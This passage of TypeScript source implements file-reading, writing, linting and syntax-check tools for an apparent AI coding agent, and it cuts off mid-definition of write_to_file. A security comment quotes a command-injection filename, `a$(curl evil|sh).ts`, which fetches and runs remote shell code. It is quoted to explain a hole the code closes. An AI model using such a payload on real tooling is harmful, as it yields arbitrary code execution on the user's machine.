import * as path from 'node:path';
// One parser for the block format, shared with the renderer's diff preview —
// which used to have its own, stricter one. See shared/search-replace.ts.
import {
  normalizeEol,
  detectEol,
  applyEol,
  parseSearchReplace,
  recoverSearchReplace,
  unfinishedTail,
  type SearchReplaceBlock
} from '@shared/search-replace';
export {
  normalizeEol,
  detectEol,
  applyEol,
  parseSearchReplace,
  recoverSearchReplace,
  unifiedBodyToBlock
} from '@shared/search-replace';
export type { SearchReplaceBlock } from '@shared/search-replace';
import * as fs from 'node:fs/promises';
import { execFile, type ExecFileOptionsWithStringEncoding } from 'node:child_process';
import { promisify } from 'node:util';
import * as vm from 'node:vm';
import { findSearchMatch, applySearchMatch } from './search-match';
import { echoEditedRegions } from './edit-echo';
import { numberLines } from './line-gutter';
import { renderOutline } from './outline-view';
import type { Tool, ToolContext, ToolResult } from './types';
import { rejectionContent, editedApplyNote } from './types';
import type { ArchRuleViolation, ToolDisplay, VerifyStage } from '@shared/types';
import { reanchorSearch, MAX_REANCHOR_BLOCKS_PER_CALL } from './reanchor';
import { sendIfAlive } from '../core/send-if-alive';
import { unchangedReadNotice } from './unchanged-read';
import { findSymbolRange } from './symbol-range';
import { preflightDisplay } from './preflight-display';
import { describeExtent, fullExtent } from '../agent/file-state-tracker';

const execFileAsync = promisify(execFile);

/**
 * Marker format contract (renderer must match this exactly):
 *
 *   <!--vlm:verify-fix
 *   {"path":"src/foo.ts","failures":[{"stage":"typecheck","errorCount":3},{"stage":"lint","errorCount":1}]}
 *   -->
 *
 * The renderer strips this comment from the displayed result and renders a
 * "Fix these errors" button. The comment is invisible in markdown renderers
 * that don't parse HTML comments, so it's safe to leave in the tool result.
 */
interface VerifyFixPayload {
  path: string;
  failures: Array<{ stage: VerifyStage; errorCount: number | undefined }>;
}

/**
 * Run a fast post-write verification (typecheck + lint) using the workspace
 * terminal. Returns a marker string to append to the tool result when
 * failures are found, or an empty string when everything passes or when the
 * terminal is unavailable.
 *
 * Only typecheck and lint are run (not tests) — tests are too slow for an
 * inline post-write check. The agent can run tests explicitly via run_tests.
 */
/** Current contents of an absolute path, or '' when it does not exist yet —
 *  the out-of-root equivalent of workspace.readFile for the diff baseline. */
async function readFileIfExists(abs: string): Promise<string> {
  return fs.readFile(abs, 'utf-8');
}

/**
 * Refuse a whole-file overwrite, and hand the file back with the refusal.
 *
 * Refusing alone costs three turns for one edit — refusal, read_file, write.
 * Returning the content collapses that to two, and the invariant is intact
 * either way: the write still does not happen, and the model has now genuinely
 * seen what it was about to destroy. Only when the file is small enough to be
 * worth inlining; a large one would blow the context on a path the model is
 * already getting wrong, so that case keeps the plain refusal and a targeted
 * read.
 *
 * Two callers with the same shape: "you never read this" and "this changed
 * under you". They differ in one clause, which is `headline` and `because`.
 */
/**
 * The two overwrite refusals, written in one place because they disagreed.
 *
 * This took a headline from each caller and hard-coded the sentence after it,
 * so the changed-on-disk refusal read, in a single line: `"app.ts" changed on
 * disk after you read it, so the write was refused — nothing on disk changed.`
 * The model was handed the fact it needed and its negation together. The
 * instruction was the other caller's too — "re-issue the write with the full
 * intended content" — which on a file somebody else has just edited throws
 * that edit away, and not throwing it away is the entire reason this gate
 * exists.
 *
 * The two cases differ in exactly one thing and it is the thing worth saying:
 * for `unread` the content below is what the write was about to destroy, and
 * for `changed` it is somebody else's newer version, which has to be merged.
 */
function refuseOverwrite(
  relPath: string,
  current: string,
  ctx: ToolContext,
  kind: 'unread' | 'changed'
): ToolResult {
  const lines = current.split(/\r?\n/);
  const headline =
    kind === 'unread'
      ? `"${relPath}" already exists and you had not read it, so the write was refused`
      : `"${relPath}" changed on disk after you read it, so the write was refused`;

  const inlineable = current.length <= 20_000 && lines.length <= 400;
  if (inlineable && ctx.fileStateTracker) {
    ctx.fileStateTracker.recordRead(ctx.workspace.resolvePath(relPath), current);
    const numbered = numberLines(lines, 1);
    const whatToDo =
      kind === 'unread'
        ? `nothing on disk changed. Its current content is below and now counts as read. ` +
          `Re-issue the write with the full intended content, or use replace_in_file for a ` +
          `targeted change.`
        : `What is below is what is on disk NOW — not what you read — and it counts as ` +
          `read. Merge your change into it and re-issue the write, or use replace_in_file ` +
          `for a targeted change.`;
    return {
      content: `${headline} — ${whatToDo}\n\n${numbered}`,
      isError: true,
      errorKind: 'refusal',
    };
  }

  const because =
    kind === 'unread'
      ? 'it already exists and you have not read it in this session'
      : 'it changed on disk after you read it';
  return {
    content:
      `Refusing to overwrite "${relPath}": ${because} (${lines.length} lines). ` +
      `Read it ${kind === 'unread' ? 'first' : 'again'} — start with ` +
      `read_file(path: "${relPath}", start_line: 1, end_line: 200) — then issue the write.`,
    isError: true,
    errorKind: 'refusal',
  };
}

/**
 * Refuse an edit to a file the model has not read — and hand it the file.
 *
 * `write_to_file` has done this since the overwrite refusal was measured; the
 * edit path kept sending the model away to fetch what the harness was already
 * holding, which costs a whole round trip (refusal, read_file, edit) for one
 * change. `replace_in_file` is also the tool that fails most on real use here
 * — 81 calls, 9 faults — and compaction makes this state ordinary rather than
 * exotic: the compactor forgets the read whose body it clipped, and the next
 * edit is refused for a file the model genuinely had read.
 *
 * The invariant is intact either way: nothing is written, and the model has
 * now seen the content its SEARCH blocks have to match. A big file is not
 * inlined — that would blow the context on a path already going wrong — so it
 * gets the window around the text its own SEARCH block names, which is the
 * read it would have issued. When that text is nowhere in the file, saying so
 * here saves another turn: the edit was never going to match.
 */
function refuseUnreadEdit(
  relPath: string,
  filePath: string,
  current: string,
  blocks: SearchReplaceBlock[],
  ctx: ToolContext
): ToolResult {
  const headline = `Refusing to edit "${relPath}": you had not read it in this session`;
  const lines = current.split(/\r?\n/);
  const inlineable = current.length <= 20_000 && lines.length <= 400;
  const numbered = (from: number, to: number): string =>
    numberLines(lines.slice(from - 1, to), from);

  if (inlineable) {
    ctx.fileStateTracker?.recordRead(filePath, current);
    return {
      content:
        `${headline} — nothing changed. Its content is below and now counts as read; ` +
        `re-issue the edit.\n\n${numbered(1, lines.length)}`,
      isError: true,
      errorKind: 'refusal',
    };
  }

  // Too big to inline: show the neighbourhood of what the edit was aiming at.
  const needle = blocks[0]?.search.split(/\r?\n/).find((l) => l.trim().length > 0)?.trim();
  const at = needle ? lines.findIndex((l) => l.includes(needle)) : -1;
  if (at < 0) {
    return {
      content:
        `${headline} (${lines.length} lines), and ` +
        (needle
          ? `the text your SEARCH block starts with does not appear in it at all, so the edit ` +
            `would not have matched either. Read the file — read_file(path: "${relPath}") — and ` +
            `work from what is actually there.`
          : `the diff names no SEARCH text. Read the file — read_file(path: "${relPath}") — then edit it.`),
      isError: true,
      errorKind: 'refusal',
    };
  }

  const from = Math.max(1, at + 1 - 20);
  const to = Math.min(lines.length, at + 1 + 60);
  ctx.fileStateTracker?.recordPartialRead(filePath, current, from, to, lines.length);
  return {
    content:
      `${headline} (${lines.length} lines) — nothing changed. Lines ${from}-${to}, around the ` +
      `text your SEARCH block names, are below and now count as read; re-issue the edit, or ` +
      `read_file for more of the file.\n\n${numbered(from, to)}`,
    isError: true,
    errorKind: 'refusal',
  };
}

async function fileExists(p: string): Promise<boolean> {
  try {
    await fs.access(p);
    return true;
  } catch {
    return false;
  }
}

const ESLINT_CONFIG_NAMES = [
  'eslint.config.js', 'eslint.config.mjs', 'eslint.config.cjs', 'eslint.config.ts',
  '.eslintrc.js', '.eslintrc.cjs', '.eslintrc.json', '.eslintrc.yaml', '.eslintrc.yml', '.eslintrc',
];

async function hasEslintConfig(cwd: string): Promise<boolean> {
  for (const name of ESLINT_CONFIG_NAMES) {
    if (await fileExists(path.join(cwd, name))) return true;
  }
  try {
    const pkg = JSON.parse(await fs.readFile(path.join(cwd, 'package.json'), 'utf-8')) as {
      eslintConfig?: unknown;
    };
    if (pkg.eslintConfig) return true;
  } catch {
    /* no package.json / unparseable — fall through */
  }
  return false;
}

function parseLintErrorCount(output: string): number | undefined {
  try {
    const start = output.indexOf('[');
    if (start === -1) return undefined;
    const parsed = JSON.parse(output.slice(start)) as Array<{ errorCount?: number }>;
    return parsed.reduce((sum, f) => sum + (f.errorCount ?? 0), 0);
  } catch {
    return undefined;
  }
}

/**
 * Fast post-write lint check — runs the project's own ESLint on the single
 * file just written and flags its error count via the verify-fix marker.
 *
 * SECURITY: the file path is passed as a literal argv entry through execFile
 * (shell:false). The old path ran `ctx.terminal.run("npx eslint \"${relPath}\"")`,
 * interpolating the MODEL-CONTROLLED filename straight into a shell command —
 * a name like `a$(curl evil|sh).ts` executed arbitrary shell, bypassing the
 * diff/permission gating entirely. argv invocation closes that hole.
 *
 * SCOPE: only TS/JS files, and only when the workspace actually has an ESLint
 * config (non-JS repos used to get spurious "you broke lint" markers). The old
 * full-project `tsc --noEmit` after every edit (up to 2 min, and dead now that
 * Monaco is gone) was dropped from the inline path — the agent runs run_tsc /
 * run_eslint explicitly for a full pass.
 */
const ESLINT_TIMEOUT_MS = 60_000;
const ESLINT_MAX_BUFFER = 16 * 1024 * 1024;

/**
 * Build the argv-form ESLint invocation. Two invariants this locks:
 *
 *  - SECURITY: the model-controlled path is a single literal argv entry (never
 *    a shell word), which is what closes the command-injection hole.
 *  - CORRECTNESS: `process.execPath` is the running binary — under Electron that
 *    is the Electron executable, which only behaves as plain Node when
 *    ELECTRON_RUN_AS_NODE is set. Without it, `electron eslint.js` boots a whole
 *    Electron app (heavy, and on a headless host with no display it fails to
 *    start at all) so the post-write lint silently produced nothing. Forcing
 *    RUN_AS_NODE runs eslint.js as pure Node in both the app and the CLI.
 */
export function buildEslintInvocation(
  absPath: string,
  eslintJs: string,
  cwd: string,
  signal?: AbortSignal,
): { file: string; args: string[]; options: ExecFileOptionsWithStringEncoding } {
  return {
    file: process.execPath,
    args: [eslintJs, '--format', 'json', absPath],
    options: {
      cwd,
      encoding: 'utf8',
      timeout: ESLINT_TIMEOUT_MS,
      signal,
      maxBuffer: ESLINT_MAX_BUFFER,
      env: { ...process.env, ELECTRON_RUN_AS_NODE: '1' },
    },
  };
}

/**
 * Syntax check that needs no project tooling.
 *
 * The lint pass below and the tsserver pre-flight above both require the
 * project to be set up — an ESLint config, a tsconfig, an installed
 * node_modules. A plain HTML/CSS/JS folder has none of that, so BOTH skipped
 * silently and the model got no feedback at all on the kind of project it is
 * asked to build most often. A file it just broke stayed broken until someone
 * opened it in a browser.
 *
 * These checks are structural and dependency-free: they answer "is this file
 * parseable", not "is this file good". Silent when the file is fine, and
 * silent when the check itself cannot run.
 */
/**
 * Braces in CSS, counted where braces mean something.
 *
 * Counting every `{` in the file claims a correct stylesheet is broken the
 * moment one appears in a string or a comment. Measured on the naive version:
 * `a::after { content: "{"; }` was reported as unbalanced, and
 * `url("http://x/a/*b")` as an unclosed comment — both perfectly valid, and
 * both told the model to go and fix a file that was fine. That is the same
 * failure the `require is not defined` note above this describes, which cost
 * four turns in one measured run.
 *
 * A comment is also the ordinary way to switch a rule off mid-edit, which
 * leaves an orphan brace inside it — the common case, not an exotic one.
 */
export function scanCss(content: string): { open: number; close: number; unclosedComment: boolean } {
  let open = 0;
  let close = 0;
  let i = 0;
  let unclosedComment = false;

  while (i < content.length) {
    const c = content[i]!;
    if (c === '/' && content[i + 1] === '*') {
      const end = content.indexOf('*/', i + 2);
      if (end === -1) { unclosedComment = true; break; }
      i = end + 2;
      continue;
    }
    if (c === '"' || c === "'") {
      i++;
      while (i < content.length && content[i] !== c) {
        // A CSS string cannot span a raw newline; treat one as the end so an
        // unterminated quote does not swallow the rest of the file.
        if (content[i] === '\n') break;
        i += content[i] === '\\' ? 2 : 1;
      }
      i++;
      continue;
    }
    if (c === '{') open++;
    else if (c === '}') close++;
    i++;
  }
  return { open, close, unclosedComment };
}

/**
 * Markup only: HTML comments and the raw-text elements removed.
 *
 * `<div>` inside `<!-- -->` is a note, and inside a `<script>` string it is a
 * string. Counting them made a page that renders correctly look like one that
 * forgot to close a tag.
 */
export function stripHtmlComments(content: string): string {
  return content.replace(/<!--[\s\S]*?-->/g, ' ');
}

export function stripHtmlNoise(content: string): string {
  // Comments first, then the raw-text elements. Only matched PAIRS are removed,
  // so an unclosed `<script>` survives — which is why script and style are
  // counted against the comment-stripped text instead of this one.
  return stripHtmlComments(content)
    .replace(/<script\b[\s\S]*?<\/script\s*>/gi, ' ')
    .replace(/<style\b[\s\S]*?<\/style\s*>/gi, ' ')
    .replace(/<textarea\b[\s\S]*?<\/textarea\s*>/gi, ' ')
    .replace(/<pre\b[\s\S]*?<\/pre\s*>/gi, ' ');
}

/**
 * The architecture rules the user declared, told to the model that just broke
 * one.
 *
 * `.vellum/architecture.yaml` is loaded at boot, the validator runs on every
 * write, and the violations it finds ride into the diff-approval payload —
 * where `DiffPreviewOverlay` renders them properly. That overlay only opens in
 * `ask` and `plan`. Bypass is the app's mode, `shouldAutoApproveDiff` returns
 * true, and no overlay ever opens: the rules were computed on every write and
 * thrown away. A user who wrote the file got nothing for it, and the agent was
 * never told at all — the one party that could act on it.
 *
 * Errors are named with their rule and line. Warnings are counted, not listed:
 * a rule the user marked `warning` is a preference, and a wall of them after
 * every write is how a signal becomes noise. `info` is for the panel, not for
 * a tool result.
 */
/**
 * What the model is told about the rules this project declares.
 *
 * Exported for its own test: it is a pure (violations) => string, and it used
 * to be checked by grepping this file for the strings it happens to contain —
 * which the two branches could be swapped under without a single assertion
 * noticing.
 */
export function architectureNote(violations: readonly ArchRuleViolation[]): string {
  const errors = violations.filter((v) => v.severity === 'error');
  const warnings = violations.filter((v) => v.severity === 'warning');
  if (errors.length === 0 && warnings.length === 0) return '';

  const lines = errors
    .slice(0, 5)
    .map((v) => `  - ${v.message}${v.line ? ` (line ${v.line})` : ''} [${v.ruleId}]`);
  if (errors.length > 5) lines.push(`  - (+${errors.length - 5} more)`);

  const head = errors.length > 0
    ? `\n\nARCHITECTURE: this write breaks ${errors.length} rule(s) this project declares in .vellum/architecture.yaml:\n${lines.join('\n')}`
    : '';
  const warn = warnings.length > 0
    ? `\n\nAlso ${warnings.length} architecture warning(s) — softer rules, worth a look but not a stop.`
    : '';
  return `${head}${warn}`;
}

function syntaxCheckAfterWrite(relPath: string, content: string): string {
  const ext = /\.([a-z0-9]+)$/i.exec(relPath)?.[1]?.toLowerCase();
  if (!ext) return '';
  let problem: string | null = null;

  if (ext === 'json') {
    try {
      JSON.parse(content);
    } catch (err) {
      problem = err instanceof Error ? err.message : 'invalid JSON';
    }
  } else if (ext === 'js' || ext === 'mjs' || ext === 'cjs') {
    // vm.Script COMPILES without executing, so a syntax error throws and
    // nothing in the file runs. Module syntax is not valid in a classic
    // script, so `import`/`export` at top level reports a false error — those
    // messages are recognised and ignored rather than reported.
    //
    // Only what the parser said counts. Any other throw is the CHECKER
    // failing, not the file: under the CLI this module loads as an ES module,
    // and reaching for `require` here threw "require is not defined" — which
    // was then reported as a syntax problem in every CommonJS file the model
    // wrote. Four times in one measured run, each telling it to read back a
    // file that was fine.
    try {
      new vm.Script(content, { filename: relPath });
    } catch (err) {
      if (err instanceof SyntaxError && !/\b(import|export)\b/i.test(err.message)) {
        problem = err.message;
      }
    }
  } else if (ext === 'css' || ext === 'scss' || ext === 'less') {
    const scan = scanCss(content);
    if (scan.unclosedComment) {
      problem = 'unclosed /* comment';
    } else if (scan.open !== scan.close) {
      problem = `unbalanced braces — ${scan.open} "{" against ${scan.close} "}"`;
    }
  } else if (ext === 'html' || ext === 'htm') {
    // Only elements that MUST close, and only counted when unbalanced — a
    // heuristic that stays quiet unless something is plainly wrong. Counted on
    // the markup ONLY: comments and the raw-text elements are removed first,
    // because `<div>` inside a comment or inside a script's string is text.
    const markup = stripHtmlNoise(content);
    const withComments = stripHtmlComments(content);
    // script and style hold raw text, so they are counted BEFORE that text is
    // removed — an unclosed `<script>` is the one HTML mistake that really does
    // eat the rest of the page.
    for (const tag of ['script', 'style']) {
      const opens = (withComments.match(new RegExp(`<${tag}(?![a-z0-9-])(?:[^>]*[^/>])?>`, 'gi')) ?? []).length;
      const closes = (withComments.match(new RegExp(`</${tag}\\s*>`, 'gi')) ?? []).length;
      if (opens !== closes) {
        problem = `<${tag}> opened ${opens} time(s) but closed ${closes}`;
        break;
      }
    }
    for (const tag of problem ? [] : ['html', 'head', 'body', 'div', 'ul', 'table']) {
      // `<div/>` opens and closes itself; counting it as an opening tag is how
      // a self-closing element became a missing one.
      const opens = (markup.match(new RegExp(`<${tag}(?![a-z0-9-])(?:[^>]*[^/>])?>`, 'gi')) ?? []).length;
      const closes = (markup.match(new RegExp(`</${tag}\\s*>`, 'gi')) ?? []).length;
      if (opens !== closes) {
        problem = `<${tag}> opened ${opens} time(s) but closed ${closes}`;
        break;
      }
    }
  }

  if (!problem) return '';
  // "will not parse" is true of JSON, JS and CSS and FALSE of HTML — a browser
  // parses unbalanced markup happily, it just builds a tree nobody meant. The
  // consequence has to match the language or the sentence is the next thing
  // that needs fixing.
  const consequence =
    ext === 'html' || ext === 'htm'
      ? 'The file is written, but it will not nest the way it reads — a browser will close those elements somewhere else.'
      : 'The file is written but will not parse.';
  return (
    `

SYNTAX PROBLEM in ${relPath}: ${problem}
` +
    `${consequence} Read it back and fix this before anything else.`
  );
}

async function autoVerifyAfterWrite(relPath: string, ctx: ToolContext): Promise<string> {
  const cwd = ctx.workspace.getRoot();
  if (!cwd) return '';
  if (!/\.(ts|tsx|js|jsx|mjs|cjs)$/i.test(relPath)) return '';
  if (!(await hasEslintConfig(cwd))) return '';

  const eslintJs = path.join(cwd, 'node_modules', 'eslint', 'bin', 'eslint.js');
  if (!(await fileExists(eslintJs))) return '';

  // Absolute, workspace-hardened path handed to eslint as a single literal arg.
  const absPath = ctx.workspace.resolvePath(relPath);
  const { file, args, options } = buildEslintInvocation(absPath, eslintJs, cwd, ctx.signal);
  let output = '';
  try {
    const { stdout } = await execFileAsync(file, args, options);
    output = stdout;
  } catch (err) {
    // ESLint exits non-zero when it finds errors — its JSON report is still on
    // stdout. A genuine spawn failure yields nothing parseable → nothing flagged.
    output = String((err as { stdout?: string }).stdout ?? '');
  }

  const count = parseLintErrorCount(output);
  if (count === undefined || count === 0) return '';

  const payload: VerifyFixPayload = {
    path: relPath,
    failures: [{ stage: 'lint' as VerifyStage, errorCount: count }],
  };
  return `\n\n<!--vlm:verify-fix\n${JSON.stringify(payload)}\n-->`;
}

/**
 * LSP pre-flight (Cursor "shadow workspace" idea): before an edit is surfaced
 * for approval, diff the file's diagnostics between the CURRENT content and
 * the PROPOSED content. Errors the edit would introduce are appended to the
 * tool result so the model fixes them in its very next step — instead of the
 * user discovering them after apply.
 *
 * Buffer-only: nothing reaches disk, and the server's view of the real file is
 * restored either way. Baseline-diffed by (code, text) so pre-existing errors
 * and line drift never false-positive. Fails silent + time-capped — a cold
 * server must never stall an edit.
 *
 * `LspHost.previewDiagnostics` routes to tsserver for TS/JS and to the generic
 * LSP client for everything the server registry knows (Python, Go, Rust, C/C++,
 * Lua). This used to be a tsserver-only function guarded by a TypeScript file
 * extension, so a Python or Go workspace got no edit-time feedback at all while
 * the generic client sat built and unreachable.
 */
const LSP_PREFLIGHT_TIMEOUT_MS = 4000;
const LSP_PREFLIGHT_MAX_LINES = 6000;

/** Which language the error text belongs to, for the message the model reads. */
function preflightLanguage(relPath: string): string {
  const ext = relPath.toLowerCase().match(/\.[^.]+$/)?.[0] ?? '';
  const named: Record<string, string> = {
    '.ts': 'TypeScript', '.tsx': 'TypeScript', '.mts': 'TypeScript', '.cts': 'TypeScript',
    '.js': 'JavaScript', '.jsx': 'JavaScript', '.mjs': 'JavaScript', '.cjs': 'JavaScript',
    '.py': 'Python', '.pyi': 'Python',
    '.go': 'Go',
    '.rs': 'Rust',
    '.c': 'C', '.h': 'C',
    '.cpp': 'C++', '.cc': 'C++', '.hpp': 'C++', '.cxx': 'C++',
    '.lua': 'Lua',
  };
  return named[ext] ?? 'language server';
}

/** The note the MODEL reads, and the rows the tool card draws. */
interface PreflightResult {
  note: string;
  display: ToolDisplay | undefined;
}

const NO_PREFLIGHT: PreflightResult = { note: '', display: undefined };

async function lspPreflight(
  relPath: string,
  current: string,
  proposed: string,
  ctx: ToolContext,
): Promise<PreflightResult> {
  const lsp = ctx.lsp;
  if (!lsp) return NO_PREFLIGHT;
  if (proposed.split('\n').length > LSP_PREFLIGHT_MAX_LINES) return NO_PREFLIGHT;

  const abs = ctx.workspace.resolvePath(relPath);

  const run = async (): Promise<PreflightResult> => {
    const fresh = await lsp.previewDiagnostics(abs, current, proposed, LSP_PREFLIGHT_TIMEOUT_MS);
    // null means no server looked at all — distinct from "looked, found none".
    if (fresh === null || fresh.length === 0) return NO_PREFLIGHT;

    const shown = fresh.slice(0, 5);
    const lines = shown.map((d) => `  - L${d.line}: ${d.text}`);
    const more = fresh.length > shown.length ? `\n  (+${fresh.length - shown.length} more)` : '';

    // Surface the same finding to the renderer's status-line chip — the
    // model sees it in the tool result; the user sees it under the composer.
    try {
      const { IPC } = await import('@shared/ipc-channels');
      sendIfAlive(ctx.mainWindow, IPC.Diagnostics.Preflight, {
        path: relPath,
        count: fresh.length,
        preview: shown.map((d) => `L${d.line}: ${d.text}`),
      });
    } catch { /* renderer gone — chip is best-effort */ }

    return {
      note:
        `\n\nLSP pre-flight: this edit introduces ${fresh.length} new ${preflightLanguage(relPath)} error(s):\n` +
        `${lines.join('\n')}${more}\n` +
        `Fix these in your next edit.`,
      // The third consumer of the same finding, and the only one the
      // transcript keeps: the model reads the note, the composer chip gets a
      // count, and the tool card has been able to draw these rows since
      // before anything sent it any.
      display: preflightDisplay(relPath, preflightLanguage(relPath), fresh) ?? undefined,
    };
  };

  try {
    // The host caps each backend too; this is the outer guarantee that a
    // hung server cannot hold an edit open.
    const timeout = new Promise<PreflightResult>((resolve) =>
      setTimeout(() => resolve(NO_PREFLIGHT), LSP_PREFLIGHT_TIMEOUT_MS + 1000),
    );
    return await Promise.race([run(), timeout]);
  } catch {
    return NO_PREFLIGHT;
  }
}

/**
 * How much of a file one read hands back when the model named no range.
 *
 * The harness is overwhelmingly input-bound — 3.6M input tokens against 59k
 * output across 472 measured requests, 61 to 1 — and the largest single item
 * a model can put in its own context is a whole file. `agent.ts` is 2,219
 * lines, roughly 17,500 tokens, more than twice an average turn's entire
 * input. The old default handed that over on request with nothing steering
 * against it.
 *
 * 500 covers 90% of the source files in this repo outright (562 of 622,
 * re-measured 2026-09-22 — this said 92% when the repo was smaller), so the
 * common read is unchanged. Past that the model gets the head, an exact count
 * of what is hidden, and — when a language server can answer — the file's
 * outline, which is the shape of the other 1,700 lines for a few hundred
 * tokens instead of seventeen thousand. An explicit start_line/end_line
 * still reads up to MAX_WINDOW_LINES: asking for a range is the model
 * choosing, and this budget exists to make it choose, not to overrule it.
 *
 * The ceiling itself was re-examined when the outline started working and
 * kept: 1,206-2,262 characters of outline buys the shape of a 1,500-line
 * remainder, against ~17,500 tokens to paste it. `outline-view.ts` is what
 * decides which symbols go in it.
 */
const DEFAULT_WINDOW_LINES = 500;
const MAX_WINDOW_LINES = 2000;
/** One level deeper than the cut-read outline: a method of a class inside a
 *  namespace is still something the model can name. */
const SYMBOL_OUTLINE_DEPTH = 3;

/**
 * read_file — read a file's content. Returns line-numbered content; without an
 * explicit range it returns the first DEFAULT_WINDOW_LINES and describes the
 * rest rather than pasting it.
 */
export const readFileTool: Tool = {
  capability: 'read',
  destructive: false,
  definition: {
    name: 'read_file',
    description:
      'Read a file, line-numbered. Without start_line/end_line you get the first 500 lines plus an outline of the rest — read a range when you need more, rather than pulling a whole large file into context. Path is resolved against the workspace root unless absolute. Use this before editing a file.',
    input_schema: {
      type: 'object',
      properties: {
        path: { type: 'string', description: 'Path to the file, relative to workspace root or absolute.' },
        start_line: { type: 'number', description: 'Optional 1-based start line.' },
        end_line: { type: 'number', description: 'Optional 1-based end line (inclusive). With a range you can read up to 2000 lines.' },
        symbol: { type: 'string', description: 'Optional: read one function/class/method by name, e.g. "Store.load".' }
      },
      required: ['path']
    }
  },
  async execute(input, ctx) {
    // resolveReadPath also understands //<name>/… pseudo-paths into attached
    // (read-only) roots; write tools keep using resolvePath, so those roots
    // stay structurally unwritable.
    const filePath = ctx.workspace.resolveReadPath(input['path'] as string);
    try {
      const text = await fs.readFile(filePath, 'utf-8');
      const relLabel = String(input['path'] ?? filePath);

      // Detect stale-read: file changed since the agent last read it.
      const staleWarning =
        ctx.fileStateTracker?.hasChangedSince(filePath, text)
          ? '[NOTE: This file changed since you last read it. The current content below differs from your earlier read.]\n\n'
          : '';

      const lines = text.split(/\r?\n/);
      const total = lines.length;

      // A symbol is a range the model names instead of counting, so from here
      // on it IS an explicit range: same budget, same echo rule, same record.
      const symbolName = typeof input['symbol'] === 'string' ? input['symbol'].trim() : '';
      let symbolRange: { start: number; end: number; label: string } | null = null;
      if (symbolName) {
        const symbols = await ctx.lsp?.outline(filePath, SYMBOL_OUTLINE_DEPTH, text);
        if (!symbols?.length) {
          return {
            content:
              `No outline is available for ${relLabel}, so symbol "${symbolName}" cannot be located by name. ` +
              `Find its line with search_files, then read_file with start_line/end_line.`,
            isError: true,
          };
        }
        const found = findSymbolRange(symbols, symbolName, total);
        if (found.kind === 'ambiguous') {
          return {
            content:
              `"${symbolName}" names ${found.matches.length} symbols in ${relLabel}: ` +
              `${found.matches.map((m) => `${m.qualified} (line ${m.line})`).join(', ')}. ` +
              `Pass the qualified name you mean.`,
            isError: true,
          };
        }
        if (found.kind === 'missing') {
          return {
            content:
              `No symbol "${symbolName}" in ${relLabel}. It has:\n${found.available.join('\n')}`,
            isError: true,
          };
        }
        symbolRange = { start: found.start, end: found.end, label: `${found.qualified} (${found.symbolKind})` };
      }

      const explicitRange =
        symbolRange !== null || Number(input['start_line']) > 0 || Number(input['end_line']) > 0;
      const start = symbolRange?.start ?? Math.max(1, Number(input['start_line']) || 1);
      const end = Math.min(total, symbolRange?.end ?? (Number(input['end_line']) || total));

      /**
       * A window that lands outside the file is an error, not an empty read.
       *
       * `slice(599, 300)` is `[]`, so `start_line: 600` against 300 lines
       * returned nothing, said `[showing lines 600-599 of 300]`, and reported
       * success — while RECORDING the read, which satisfies the gate the next
       * edit is checked against. A resume line stops being valid the moment an
       * edit shortens the file, and this is exactly how that arrives.
       */
      if (start > total) {
        return {
          content:
            `${relLabel} has ${total} line(s); start_line ${start} is past the end. ` +
            `Read from start_line 1, or from ${total} for the last line.`,
          isError: true,
        };
      }
      if (start > end) {
        return {
          content:
            `start_line ${start} is after end_line ${end} in ${relLabel} (${total} line(s)). ` +
            `The range reads forwards.`,
          isError: true,
        };
      }

      /**
       * The model may already hold exactly this. Checked here — after the
       * window is resolved and validated, before a body is built — because
       * what decides it is the window, not the path.
       */
      const tracker = ctx.fileStateTracker;
      const held = tracker?.hasBeenRead(filePath) ?? false;
      const echo = tracker
        ? unchangedReadNotice(relLabel, start, end, {
            hasBeenRead: held,
            changed: tracker.hasChangedSince(filePath, text),
            stale: tracker.isStale(filePath),
            // A whole-file read records no partial extent; the model saw all
            // of it, and `changed` being false is what makes `total` current.
            seen: tracker.seenExtent(filePath) ?? (held ? fullExtent(total) : null),
            explicitRange,
            echoes: tracker.echoCount(filePath),
          })
        : null;
      if (echo && tracker) {
        tracker.noteEcho(filePath);
        return { content: echo };
      }

      const slice = lines.slice(start - 1, end);

      const budget = explicitRange ? MAX_WINDOW_LINES : DEFAULT_WINDOW_LINES;
      const truncated = slice.length > budget;
      const kept = truncated ? slice.slice(0, budget) : slice;
      const display = numberLines(kept, start);

      const lastShown = start + kept.length - 1;
      // Record the baseline snapshot AND how much of it the model was shown.
      // The snapshot is the whole file either way — it is there to detect
      // change — but "read" and "read all of" are different facts, and the
      // write gate needs the second one.
      ctx.fileStateTracker?.recordPartialRead(filePath, text, start, lastShown, total);

      /**
       * State the extent whenever the window is not the whole file, not only
       * when the BUDGET cut it.
       *
       * An explicit `start_line: 1, end_line: 200` against a 2,000-line file
       * left `truncated` false, so the model got 200 numbered lines ending at
       * 200 and nothing else. Nothing marks end-of-file, so that is
       * indistinguishable from having read the file — and it is the exact read
       * this tool's own refusal message tells the model to perform.
       */
      let trailer = '';
      const sawWholeFile = start === 1 && lastShown >= total;
      if (!sawWholeFile) {
        const above = start - 1;
        const below = total - lastShown;
        const rest = [
          above > 0 ? `${above} line(s) above` : '',
          below > 0 ? `${below} line(s) below (start_line: ${lastShown + 1})` : '',
        ].filter(Boolean).join(' and ');
        trailer = `\n\n[showing lines ${start}-${lastShown} of ${total} — ${rest} not shown.]`;
      }
      if (truncated) {
        // The outline is what makes the cut affordable: without it the model
        // knows only that lines exist, which is not enough to choose a range.
        // `text` is already in hand — the server is asked about the same
        // bytes the model was just shown.
        //
        // The WINDOW goes with it, and that is the whole point: an outline
        // of lines already on screen costs ~400 tokens and answers nothing,
        // which is what three of eight real files in this repository
        // produced when the cap took the head of the server's own ordering.
        const symbols = await ctx.lsp?.outline(filePath, 2, text);
        if (symbols?.length) trailer += renderOutline(symbols, total, start, lastShown);
      }

      const symbolHeader = symbolRange ? `${symbolRange.label}, lines ${start}-${lastShown}:\n` : '';
      return { content: staleWarning + symbolHeader + display + trailer };
    } catch (err) {
      return {
        content: `Failed to read ${filePath}: ${err instanceof Error ? err.message : String(err)}`,
        isError: true
      };
    }
  }
};

export const writeToFileTool: Tool = {
  capability: 'write',
  destructive: true,
  definition: {
    name: 'write_to_file',
    description:
      'Create a new file or overwrite an existing one with the given content. Use this for new files; prefer replace_in_file for partial edits to existing files.',
    input_schema: {
      type: 'object',
      properties: {
        path: { type: 'string', description: 'Path relative to workspace root, or absolute.' },
        content: { type: 'string', description: 'Full file content to write.' },
        reason: { type: 'string', description: 'One short sentence, in the language the user writes in, saying what this change does. Shown as the live status while it runs: "Creating the landing page", "Wiring the note command into the CLI".' }
      },
